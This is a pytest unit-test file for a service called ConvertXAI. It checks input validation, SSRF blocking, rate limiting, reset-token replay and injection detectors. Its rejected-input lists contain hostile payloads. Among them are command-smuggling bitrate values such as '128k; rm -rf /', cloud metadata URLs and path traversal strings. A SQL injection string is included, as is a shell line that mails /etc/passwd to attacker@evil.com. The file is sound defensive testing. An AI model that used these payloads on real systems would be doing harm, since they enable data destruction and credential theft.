"""
ConvertXAI — Security Bounds & Negative Edge Case Unit Tests
Validates:
- Audio processing parameter clamping, range bounds, and bitrate allowlist
- Avatar URL SSRF prevention, scheme restrictions, and hostname blocklist
- In-memory rate limiter capacity bounds & LRU eviction (DDoS memory protection)
- Single-use password reset token replay prevention
- Path traversal detection and input sanitization defenses
"""

import time

import pytest
from app.api.auth import _mark_reset_token_used, _used_reset_tokens_cache
from app.schemas.auth import UpdateProfileRequest
from app.security.file_validation import is_safe_filename
from app.security.input_sanitizer import (
    detect_script_injection,
    detect_shell_injection,
    detect_sql_injection,
    sanitize_filename_input,
)
from app.security.rate_limiter import RateLimiter
from app.workers.audio_tasks import _ALLOWED_BITRATES, _AUDIO_BOUNDS, _clamp
from pydantic import ValidationError

# ── 1. Audio Processing Parameter Bounds & Bitrate Validation ─────────────────


def test_audio_clamp_valid_ranges():
    """Verify values within defined ranges return unchanged."""
    assert _clamp(1.5, *_AUDIO_BOUNDS["speed"], "speed") == 1.5
    assert _clamp(0.25, *_AUDIO_BOUNDS["speed"], "speed") == 0.25
    assert _clamp(4.0, *_AUDIO_BOUNDS["speed"], "speed") == 4.0
    assert _clamp(0.0, *_AUDIO_BOUNDS["start_seconds"], "start_seconds") == 0.0
    assert _clamp(100.0, *_AUDIO_BOUNDS["end_seconds"], "end_seconds") == 100.0
    assert _clamp(-20.0, *_AUDIO_BOUNDS["db_change"], "db_change") == -20.0
    assert _clamp(3000.0, *_AUDIO_BOUNDS["duration_ms"], "duration_ms") == 3000.0


def test_audio_clamp_out_of_bounds_raises_error():
    """Verify extreme or negative out-of-bounds parameters raise ValueError."""
    # Speed bounds: 0.25 to 4.0
    with pytest.raises(ValueError, match="is out of the allowed range"):
        _clamp(0.1, *_AUDIO_BOUNDS["speed"], "speed")
    with pytest.raises(ValueError, match="is out of the allowed range"):
        _clamp(100.0, *_AUDIO_BOUNDS["speed"], "speed")

    # DB change bounds: -60.0 to 60.0
    with pytest.raises(ValueError, match="is out of the allowed range"):
        _clamp(-61.0, *_AUDIO_BOUNDS["db_change"], "db_change")
    with pytest.raises(ValueError, match="is out of the allowed range"):
        _clamp(999.0, *_AUDIO_BOUNDS["db_change"], "db_change")

    # Duration bounds: 0 to 60,000 ms
    with pytest.raises(ValueError, match="is out of the allowed range"):
        _clamp(-5.0, *_AUDIO_BOUNDS["duration_ms"], "duration_ms")
    with pytest.raises(ValueError, match="is out of the allowed range"):
        _clamp(70_000.0, *_AUDIO_BOUNDS["duration_ms"], "duration_ms")


def test_audio_bitrate_allowlist_validation():
    """Verify that only explicitly permitted bitrates are accepted."""
    valid_bitrates = ["32k", "64k", "96k", "128k", "160k", "192k", "256k", "320k"]
    for br in valid_bitrates:
        assert br in _ALLOWED_BITRATES

    # Dangerous or unsupported bitrates must be rejected
    rejected_bitrates = [
        "1000k",
        "500k",
        "invalid",
        "128k; rm -rf /",
        "128k && id",
        "$(whoami)",
        "0k",
        "",
    ]
    for br in rejected_bitrates:
        assert br not in _ALLOWED_BITRATES


# ── 2. Avatar URL SSRF & Scheme Validation ───────────────────────────────────


def test_avatar_url_valid_https():
    """Valid HTTPS avatar URLs must pass schema validation."""
    valid_urls = [
        "https://cdn.example.com/avatars/user123.png",
        "https://images.unsplash.com/photo-1534528741775-53994a69daeb",
        "https://secure-storage.s3.amazonaws.com/uploads/photo.jpg",
    ]
    for url in valid_urls:
        req = UpdateProfileRequest(avatar_url=url)
        assert req.avatar_url == url


def test_avatar_url_rejects_insecure_schemes():
    """Insecure schemes (http, javascript, data, file, ftp) must raise ValidationError."""
    insecure_urls = [
        "http://insecure.example.com/avatar.png",
        "javascript:alert(1)",
        "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAE...",
        "file:///etc/passwd",
        "file://C:/Windows/win.ini",
        "ftp://ftp.example.com/avatar.png",
        "blob:https://example.com/uuid-blob-id",
    ]
    for url in insecure_urls:
        with pytest.raises(ValidationError):
            UpdateProfileRequest(avatar_url=url)


def test_avatar_url_rejects_ssrf_and_private_hosts():
    """Cloud IMDS endpoints, private RFC-1918 networks, and loopbacks must raise ValidationError."""
    ssrf_targets = [
        # AWS / GCP / Azure IMDS
        "https://169.254.169.254/latest/meta-data/",
        "https://169.254.169.254/computeMetadata/v1/",
        "https://metadata.google.internal/computeMetadata/v1/",
        "https://100.100.100.200/latest/meta-data/",
        # IPv4 Loopbacks
        "https://localhost/avatar.png",
        "https://localhost:8080/admin",
        "https://127.0.0.1/secrets.json",
        "https://127.0.0.2:5000/internal",
        # RFC-1918 Private Ranges
        "https://10.0.0.1/private/pic.png",
        "https://10.255.255.254/photo.png",
        "https://192.168.1.1/router-login.jpg",
        "https://192.168.0.254/avatar.png",
        "https://172.16.0.1/internal.jpg",
        "https://172.31.255.255/avatar.png",
    ]
    for url in ssrf_targets:
        with pytest.raises(ValidationError):
            UpdateProfileRequest(avatar_url=url)


# ── 3. Rate Limiter In-Memory LRU Capacity Bounds & OOM Prevention ─────────────


@pytest.mark.asyncio
async def test_rate_limiter_memory_cap_and_eviction():
    """Verify the in-memory fallback dict caps total stored keys to prevent unbounded growth."""
    limiter = RateLimiter(requests_per_minute=60, prefix="test_mem_cap")

    # Set artificial lower test cap for speed
    limiter._MAX_IN_MEMORY_KEYS = 50

    now = time.time()
    # Simulate 70 distinct client IPs connecting
    for i in range(70):
        fake_ip = f"198.51.100.{i}"
        limiter.in_memory_requests[fake_ip] = [now - (70 - i)]

    assert len(limiter.in_memory_requests) == 70

    # Trigger call evaluation with eviction logic
    class DummyClient:
        host = "203.0.113.1"

    class DummyRequest:
        client = DummyClient()
        headers = {}

    await limiter(DummyRequest())

    # After eviction, size must be capped back down (50 max - 10% evicted + 1 new)
    assert len(limiter.in_memory_requests) <= 50 + 1


# ── 4. Single-Use Password Reset Token Replay Protection ──────────────────────


@pytest.mark.asyncio
async def test_password_reset_token_single_use_replay_guard():
    """Verify that a password reset token nonce can only be consumed once."""
    test_jti = "nonce-unique-test-token-12345"

    # Clean test state
    _used_reset_tokens_cache.pop(test_jti, None)

    # First claim must succeed
    first_attempt = await _mark_reset_token_used(test_jti)
    assert first_attempt is True

    # Immediate second claim with the same nonce must be blocked
    second_attempt = await _mark_reset_token_used(test_jti)
    assert second_attempt is False

    # Cleanup
    _used_reset_tokens_cache.pop(test_jti, None)


# ── 5. Path Traversal & Input Sanitization Defenses ───────────────────────────


def test_path_traversal_detection():
    """Path traversal sequences in filenames must be detected and neutralized."""
    malicious_filenames = [
        "../../etc/passwd",
        "..\\..\\Windows\\System32\\cmd.exe",
        "safe_file/../secret.txt",
        "/etc/shadow",
        "uploads/../../root.key",
    ]
    for fn in malicious_filenames:
        assert is_safe_filename(fn) is False

    safe_filenames = [
        "document.pdf",
        "financial_report_2026.docx",
        "avatar-photo.png",
        "my.data.csv",
    ]
    for fn in safe_filenames:
        assert is_safe_filename(fn) is True


def test_filename_sanitizer():
    """Dangerous path traversal characters must be stripped from user filenames."""
    dirty_name = "../../../test_file:name/test.pdf"
    cleaned = sanitize_filename_input(dirty_name)
    assert "/" not in cleaned
    assert "\\" not in cleaned
    assert ":" not in cleaned
    assert ".." not in cleaned


def test_script_and_injection_pattern_detection():
    """Script and injection attempts in text fields must be recognized."""
    script_text = "<script>alert('pwned')</script>Hello World"
    assert detect_script_injection(script_text) is True

    sql_text = "admin' OR 1=1; DROP TABLE users; --"
    assert detect_sql_injection(sql_text) is True

    shell_text = "; cat /etc/passwd | mail attacker@evil.com"
    assert detect_shell_injection(shell_text) is True

    # Normal user text should not trigger malicious script flags
    benign_text = "Hello, I would like to request an invoice conversion for my order."
    assert detect_script_injection(benign_text) is False
    assert detect_sql_injection(benign_text) is False
    assert detect_shell_injection(benign_text) is False
